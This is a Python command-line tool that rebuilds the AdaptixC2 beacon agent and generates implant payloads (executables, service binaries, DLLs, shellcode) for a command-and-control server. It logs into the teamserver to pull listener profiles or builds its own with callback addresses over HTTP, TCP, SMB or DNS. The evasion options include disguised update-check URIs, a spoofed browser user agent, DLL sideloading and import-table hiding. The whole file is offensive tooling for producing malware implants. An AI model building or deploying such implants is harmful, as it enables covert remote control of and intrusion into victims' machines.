#!/usr/bin/env python3
"""Rebuild the AdaptixC2 beacon agent and generate payloads from the CLI.

Examples:
    plugin/adaptixc2/agent_compile.py --root /path/to/AdaptixC2 build
    plugin/adaptixc2/agent_compile.py --root . rebuild --listener my-http --out ./agent.exe
    plugin/adaptixc2/agent_compile.py --root . payload --protocol http --connect 10.0.0.5:8080 --out ./agent.exe
    plugin/adaptixc2/agent_compile.py --root . payload --listener-profile listener.json --config beacon.json --out ./agent.dll

Without --root, AXBEACON_ROOT or the current directory containing AdaptixServer/ is used.
"""

import argparse
import base64
import json
import os
import re
import secrets
import shutil
import ssl
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request
from pathlib import Path

import yaml

def _resolve_root(explicit=None):
    if explicit:
        return Path(explicit).resolve()
    env = os.environ.get("AXBEACON_ROOT")
    if env:
        return Path(env).resolve()
    script_dir = Path(__file__).resolve().parent
    for candidate in (script_dir, script_dir.parent, script_dir.parent.parent):
        if (candidate / "AdaptixServer" / "extenders" / "beacon_agent").is_dir():
            return candidate.resolve()
    cwd = Path.cwd().resolve()
    if (cwd / "AdaptixServer" / "extenders" / "beacon_agent").is_dir():
        return cwd
    return script_dir.parent.parent if script_dir.name == "tools" else cwd


def configure_root(explicit=None):
    global ROOT, BEACON_DIR, DIST_BEACON_DIR, CACHE_DIR, HELPER_BIN
    ROOT = _resolve_root(explicit)
    BEACON_DIR = ROOT / "AdaptixServer" / "extenders" / "beacon_agent"
    DIST_BEACON_DIR = ROOT / "dist" / "extenders" / "beacon_agent"
    CACHE_DIR = ROOT / ".cache"
    HELPER_BIN = CACHE_DIR / "axbeacon-gen"


configure_root()

DEFAULT_AGENT_CONFIG = {
    "os": "windows",
    "arch": "x64",
    "format": "Exe",
    "sleep": "4s",
    "jitter": 0,
    "svcname": "AgentService",
    "is_killdate": False,
    "kill_date": "",
    "kill_time": "",
    "is_workingtime": False,
    "start_time": "",
    "end_time": "",
    "iat_hiding": False,
    "is_sideloading": False,
    "sideloading_content": "",
    "dns_resolvers": "8.8.8.8,1.1.1.1,9.9.9.9",
    "doh_resolvers": "https://dns.google/dns-query,https://cloudflare-dns.com/dns-query,https://dns.quad9.net/dns-query",
    "dns_mode": "DNS (Direct UDP)",
    "user_agent": "Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0",
    "use_proxy": False,
    "proxy_type": "http",
    "proxy_host": "",
    "proxy_port": 3128,
    "proxy_username": "",
    "proxy_password": "",
    "rotation_mode": "sequential",
}


def info(msg):
    print(msg, file=sys.stderr)


def die(msg, code=1):
    print(f"axbeacon: error: {msg}", file=sys.stderr)
    raise SystemExit(code)


def run(cmd, cwd=None, env=None, capture=False):
    if os.environ.get("AXBEACON_DEBUG"):
        info("+ " + " ".join(str(c) for c in cmd))
    kwargs = {"cwd": cwd, "env": env}
    if capture:
        return subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, **kwargs)
    return subprocess.run(cmd, **kwargs)


def check_toolchain():
    missing = [tool for tool in ("make", "go", "x86_64-w64-mingw32-g++", "i686-w64-mingw32-g++") if shutil.which(tool) is None]
    if missing:
        die("missing required build tool(s): " + ", ".join(missing))


def read_agent_watermark():
    config_path = BEACON_DIR / "config.yaml"
    if config_path.is_file():
        try:
            config = yaml.safe_load(config_path.read_text(encoding="utf-8"))
        except (OSError, yaml.YAMLError):
            config = None
        if isinstance(config, dict):
            raw = config.get("agent_watermark")
            if raw is not None:
                watermark = str(raw).strip()
                if re.fullmatch(r"[0-9a-fA-F]{8}", watermark):
                    return watermark
    return "be4c0149"


def build_extender():
    check_toolchain()
    info("[*] Building beacon agent (C++ objects + Go plugin)...")
    result = run(["make", "-C", str(BEACON_DIR)])
    if result.returncode != 0:
        die(f"beacon build failed (exit {result.returncode})")

    local_dist = BEACON_DIR / "dist"
    if not local_dist.is_dir():
        die(f"build output directory not found: {local_dist}")

    DIST_BEACON_DIR.mkdir(parents=True, exist_ok=True)
    for item in local_dist.iterdir():
        target = DIST_BEACON_DIR / item.name
        if item.is_dir():
            shutil.copytree(item, target, dirs_exist_ok=True)
        else:
            shutil.copy2(item, target)

    ensure_helper()
    info(f"[+] Beacon installed in {DIST_BEACON_DIR.relative_to(ROOT)}")
    info("    C++ object changes apply to the next server build automatically.")
    info("    Restart a running AdaptixServer only after changing the Go plugin.")


def helper_needs_build():
    if not HELPER_BIN.is_file():
        return True
    helper_mtime = HELPER_BIN.stat().st_mtime
    watched = list(BEACON_DIR.glob("*.go")) + [BEACON_DIR / "go.mod", BEACON_DIR / "go.sum", ROOT / "AdaptixServer" / "go.work"]
    for path in watched:
        if path.is_file() and path.stat().st_mtime > helper_mtime:
            return True
    return False


def ensure_helper(force=False):
    if not force and not helper_needs_build():
        return
    CACHE_DIR.mkdir(parents=True, exist_ok=True)
    env = os.environ.copy()
    experiments = "jsonv2,greenteagc"
    existing = env.get("GOEXPERIMENT", "")
    env["GOEXPERIMENT"] = experiments if not existing else existing + "," + experiments
    info("[*] Building standalone payload generator...")
    result = run(
        ["go", "build", "-tags", "axbeacon", "-buildmode=exe", "-ldflags=-s -w", "-o", str(HELPER_BIN), "."],
        cwd=BEACON_DIR,
        env=env,
    )
    if result.returncode != 0:
        die(f"failed to build payload generator (exit {result.returncode})")


def normalize_format(value):
    aliases = {
        "exe": "Exe",
        "service": "Service Exe",
        "service exe": "Service Exe",
        "serviceexe": "Service Exe",
        "dll": "DLL",
        "shellcode": "Shellcode",
        "bin": "Shellcode",
    }
    key = value.strip().lower()
    value = aliases.get(key, value)
    if value not in ("Exe", "Service Exe", "DLL", "Shellcode"):
        die("--format must be one of: Exe, Service Exe, DLL, Shellcode")
    return value


def load_agent_config(path, args):
    config = dict(DEFAULT_AGENT_CONFIG)

    if path:
        try:
            raw = json.loads(Path(path).read_text(encoding="utf-8"))
        except Exception as exc:
            die(f"failed to read --config {path}: {exc}")
        if isinstance(raw, dict) and isinstance(raw.get("config"), str):
            # DialogAgent "Save profile to file" format: {"agent": "...", "config": "{...}"}
            try:
                raw = json.loads(raw["config"])
            except Exception as exc:
                die(f"invalid embedded config in {path}: {exc}")
        if not isinstance(raw, dict):
            die(f"--config {path} must contain a JSON object")
        config.update(raw)

    overrides = {
        "arch": args.arch,
        "format": args.format,
        "sleep": getattr(args, "sleep", None),
        "jitter": args.jitter,
        "svcname": args.svcname,
        "iat_hiding": args.iat_hiding,
    }
    for key, value in overrides.items():
        if value is not None:
            if key == "format":
                value = normalize_format(value)
            config[key] = value

    if getattr(args, "sideloading", None):
        try:
            content = Path(args.sideloading).read_bytes()
        except Exception as exc:
            die(f"failed to read --sideloading {args.sideloading}: {exc}")
        config["is_sideloading"] = True
        config["sideloading_content"] = base64.b64encode(content).decode("ascii")

    if config.get("arch") not in ("x64", "x86"):
        die("arch must be x64 or x86")
    if not isinstance(config.get("format"), str) or config.get("format") not in ("Exe", "Service Exe", "DLL", "Shellcode"):
        die("format must be one of: Exe, Service Exe, DLL, Shellcode")
    return config


def parse_server_profile(path):
    try:
        data = yaml.safe_load(Path(path).read_text(encoding="utf-8"))
    except (OSError, yaml.YAMLError):
        return {}
    if not isinstance(data, dict):
        return {}
    teamserver = data.get("Teamserver")
    if not isinstance(teamserver, dict):
        return {}
    result = {}
    port = teamserver.get("port")
    endpoint = teamserver.get("endpoint")
    password = teamserver.get("password")
    if port:
        result["port"] = int(port)
    if endpoint:
        result["endpoint"] = str(endpoint)
    if password:
        result["password"] = str(password)
    return result


def http_json(url, payload=None, token=None, timeout=15):
    data = None if payload is None else json.dumps(payload).encode()
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, headers=headers, method="POST" if data is not None else "GET")
    context = ssl._create_unverified_context()
    try:
        with urllib.request.urlopen(req, context=context, timeout=timeout) as response:
            body = response.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace")
        die(f"server request {url} failed ({exc.code}): {body[:300]}")
    except Exception as exc:
        die(f"server request {url} failed: {exc}")
    try:
        return json.loads(body) if body else None
    except json.JSONDecodeError:
        die(f"server returned non-JSON response from {url}: {body[:300]}")


def fetch_listener_profile(name, args):
    profile_path = Path(args.profile) if args.profile else None
    if profile_path is None:
        for candidate in (ROOT / "dist" / "profile.yaml", ROOT / "AdaptixServer" / "profile.yaml"):
            if candidate.is_file():
                profile_path = candidate
                break
    profile = parse_server_profile(profile_path) if profile_path else {}

    endpoint = profile.get("endpoint", "/endpoint")
    if args.server:
        server = args.server.rstrip("/")
        if "://" not in server:
            server = "https://" + server
        from urllib.parse import urlsplit
        parsed = urlsplit(server)
        if not parsed.path or parsed.path == "/":
            server = server + endpoint
    else:
        port = profile.get("port", 4321)
        server = f"https://127.0.0.1:{port}{endpoint}"

    password = args.password or os.environ.get("ADAPTIX_PASSWORD") or profile.get("password")
    if not password:
        die("server password not found; pass --password, set ADAPTIX_PASSWORD, or use --profile")

    login = http_json(
        server + "/login",
        {"username": args.username, "password": password, "version": "v1.2"},
    )
    token = (login or {}).get("access_token")
    if not token:
        die("login did not return an access_token")

    listeners = http_json(server + "/listener/list", token=token)
    if not isinstance(listeners, list) or not listeners:
        die("server has no listeners; create one in the UI or pass --protocol/--listener-profile")

    entry = next((item for item in listeners if isinstance(item, dict) and item.get("l_name") == name), None)
    if entry is None:
        available = ", ".join(str(item.get("l_name")) for item in listeners if isinstance(item, dict)) or "(none)"
        die(f"listener '{name}' not found; available: {available}")

    data = entry.get("l_data")
    if isinstance(data, str):
        try:
            listener_profile = json.loads(data)
        except json.JSONDecodeError as exc:
            die(f"listener '{name}' has invalid l_data: {exc}")
    elif isinstance(data, dict):
        listener_profile = data
    else:
        die(f"listener '{name}' has no profile data")

    watermark = entry.get("l_watermark") or args.listener_watermark or "deadbeef"
    info(f"[*] Using listener '{name}' ({entry.get('l_reg_name', 'unknown')}), watermark {watermark}")
    return listener_profile, watermark


def load_listener_profile(path, args):
    try:
        raw = json.loads(Path(path).read_text(encoding="utf-8"))
    except Exception as exc:
        die(f"failed to read --listener-profile {path}: {exc}")
    if isinstance(raw, str):
        try:
            raw = json.loads(raw)
        except json.JSONDecodeError as exc:
            die(f"invalid JSON string in {path}: {exc}")
    if not isinstance(raw, dict):
        die(f"--listener-profile {path} must contain a JSON object")
    if isinstance(raw.get("l_data"), str):
        try:
            raw = json.loads(raw["l_data"])
        except json.JSONDecodeError as exc:
            die(f"invalid l_data in {path}: {exc}")
    elif isinstance(raw.get("profile"), str):
        try:
            raw = json.loads(raw["profile"])
        except json.JSONDecodeError as exc:
            die(f"invalid profile field in {path}: {exc}")
    watermark = getattr(args, "listener_watermark", None) or "deadbeef"
    return raw, watermark


def make_builtin_listener_profile(args):
    key = args.encrypt_key or secrets.token_hex(16)
    if not re.fullmatch(r"[0-9a-fA-F]{32}", key):
        die("--encrypt-key must be 32 hex characters")
    protocol = args.protocol or "http"

    if protocol == "http":
        callbacks = [x.strip() for x in (args.connect or "127.0.0.1:8080").split(",") if x.strip()]
        bind_port = args.bind_port
        if bind_port is None:
            match = re.search(r":(\d+)$", callbacks[0])
            bind_port = int(match.group(1)) if match else 8080
        uris = [x.strip() for x in (args.uri or "/api/v1/status,/updates/check.php,/content.html").split(",") if x.strip()]
        return {
            "host_bind": args.bind_host or "0.0.0.0",
            "port_bind": bind_port,
            "callback_addresses": callbacks,
            "encrypt_key": key,
            "ssl": False,
            "http_method": "POST",
            "uri": uris,
            "hb_header": "X-Beacon-Id",
            "user_agent": ["Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0"],
            "host_header": [],
            "request_headers": "",
            "page-payload": "{\"status\": \"ok\", \"data\": \"<<<PAYLOAD_DATA>>>\", \"metrics\": \"sync\"}",
            "protocol": "http",
        }

    if protocol == "tcp":
        return {
            "port_bind": args.bind_port or 9000,
            "prepend_data": r"\x12\xabSimple\x20word\xa",
            "encrypt_key": key,
            "protocol": "bind_tcp",
        }

    if protocol == "smb":
        return {
            "pipename": args.pipename or "c2_pipe",
            "encrypt_key": key,
            "protocol": "bind_smb",
        }

    if protocol == "dns":
        return {
            "host_bind": args.bind_host or "0.0.0.0",
            "port_bind": args.bind_port or 53,
            "domain": args.domain or "c2.example.com",
            "pkt_size": 4096,
            "ttl": 5,
            "encrypt_key": key,
            "burst_enabled": False,
            "burst_sleep": 50,
            "burst_jitter": 0,
            "protocol": "dns",
        }

    die(f"unsupported protocol: {protocol}")


def generate_payload(args):
    if not (DIST_BEACON_DIR / "objects_http").is_dir():
        die("beacon objects are not built yet; run 'axbeacon build' or use 'axbeacon rebuild'")

    ensure_helper()

    if args.listener_profile:
        listener_profile, listener_watermark = load_listener_profile(args.listener_profile, args)
    elif args.listener:
        listener_profile, listener_watermark = fetch_listener_profile(args.listener, args)
    else:
        listener_profile, listener_watermark = make_builtin_listener_profile(args), (args.listener_watermark or "deadbeef")
        info("[*] Using synthetic listener profile (pass --listener NAME to use one from a running server)")

    if args.listener_watermark and not args.listener and not args.listener_profile:
        listener_watermark = args.listener_watermark
    if not re.fullmatch(r"[0-9a-fA-F]{1,8}", str(listener_watermark)):
        die("listener watermark must be up to 8 hex characters")

    agent_config = load_agent_config(args.config, args)
    agent_watermark = read_agent_watermark()

    spec = {
        "module_dir": str(DIST_BEACON_DIR),
        "agent_watermark": agent_watermark,
        "listener_watermark": listener_watermark,
        "listener_profile": listener_profile,
        "agent_config": agent_config,
        "output": args.out or "",
        "verbose": bool(args.verbose),
    }

    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False, encoding="utf-8") as tmp:
        json.dump(spec, tmp)
        spec_path = tmp.name

    try:
        if os.environ.get("AXBEACON_DEBUG"):
            info("+ " + str(HELPER_BIN) + " " + spec_path)
        result = subprocess.run([str(HELPER_BIN), spec_path], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    finally:
        try:
            os.unlink(spec_path)
        except OSError:
            pass

    if result.stderr:
        sys.stderr.write(result.stderr)
    if result.returncode != 0:
        die(f"payload build failed (exit {result.returncode})")
    output_path = result.stdout.strip().splitlines()[-1] if result.stdout.strip() else args.out
    resolved = Path(output_path).resolve()
    info(f"[+] Payload written to {resolved} ({resolved.stat().st_size} bytes)")
    print(str(resolved))


def add_payload_args(parser):
    parser.add_argument("--out", "-o", help="output file or directory (default: payload filename in current directory)")
    parser.add_argument("--arch", choices=["x64", "x86"], help="agent architecture (default: x64)")
    parser.add_argument("--format", help="Exe, Service Exe, DLL, or Shellcode (default: Exe)")
    parser.add_argument("--sleep", help="beacon sleep, e.g. 4s / 1m30s (default: 4s)")
    parser.add_argument("--jitter", type=int, help="beacon jitter percentage (default: 0)")
    parser.add_argument("--svcname", help="service name for Service Exe (default: AgentService)")
    parser.add_argument("--iat-hiding", action="store_true", default=None, help="enable IAT hiding")
    parser.add_argument("--sideloading", metavar="DLL", help="legit DLL to sideload when building a DLL payload")
    parser.add_argument("--config", metavar="FILE", help="agent config JSON (also accepts a DialogAgent saved profile JSON)")

    parser.add_argument("--listener", metavar="NAME", help="use the profile/watermark of a listener from a running server")
    parser.add_argument("--listener-profile", metavar="FILE", help="use a raw listener profile JSON file")
    parser.add_argument("--listener-watermark", metavar="HEX", help="listener watermark (default: deadbeef or from server)")

    parser.add_argument("--protocol", choices=["http", "tcp", "smb", "dns"], help="synthetic listener protocol when not using --listener/--listener-profile (default: http)")
    parser.add_argument("--connect", metavar="HOST:PORT[,HOST:PORT]", help="HTTP callback address(es) for the synthetic listener (default: 127.0.0.1:8080)")
    parser.add_argument("--bind-port", type=int, help="bind port for the synthetic listener")
    parser.add_argument("--bind-host", help="bind host for the synthetic listener (default: 0.0.0.0)")
    parser.add_argument("--uri", help="comma-separated HTTP URIs for the synthetic listener")
    parser.add_argument("--domain", help="DNS domain for a synthetic DNS listener")
    parser.add_argument("--pipename", help="pipe name for a synthetic SMB listener")
    parser.add_argument("--encrypt-key", help="32-hex listener encryption key for a synthetic listener (default: random)")

    parser.add_argument("--server", metavar="URL", help="Adaptix server URL for --listener (default: read port/endpoint from profile.yaml)")
    parser.add_argument("--profile", metavar="FILE", help="server profile.yaml used to find port/endpoint/password")
    parser.add_argument("--username", default="cli", help="login username for --listener (default: cli)")
    parser.add_argument("--password", help="login password for --listener (default: ADAPTIX_PASSWORD or profile.yaml)")

    parser.add_argument("--verbose", "-v", action="store_true", help="show plugin build logs and compiler output")


def main():
    parser = argparse.ArgumentParser(
        prog="axbeacon",
        description="Rebuild the AdaptixC2 beacon and generate agent payloads from bash.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument(
        "--root",
        metavar="DIR",
        help="AdaptixC2 source root (default: AXBEACON_ROOT or cwd containing AdaptixServer/)",
    )
    sub = parser.add_subparsers(dest="command", required=True)

    p_build = sub.add_parser("build", help="recompile beacon objects + plugin into dist/extenders/beacon_agent")
    p_build.set_defaults(func=lambda args: build_extender())

    p_payload = sub.add_parser("payload", help="generate a payload using the currently built beacon")
    add_payload_args(p_payload)
    p_payload.set_defaults(func=lambda args: generate_payload(args))

    p_rebuild = sub.add_parser("rebuild", help="recompile the beacon, then generate a payload")
    add_payload_args(p_rebuild)
    p_rebuild.set_defaults(func=lambda args: (build_extender(), generate_payload(args))[1])

    args = parser.parse_args()
    if args.root:
        configure_root(args.root)
        if not BEACON_DIR.is_dir():
            die(f"not an AdaptixC2 source root: {ROOT} (missing {BEACON_DIR})")
    args.func(args)


if __name__ == "__main__":
    main()
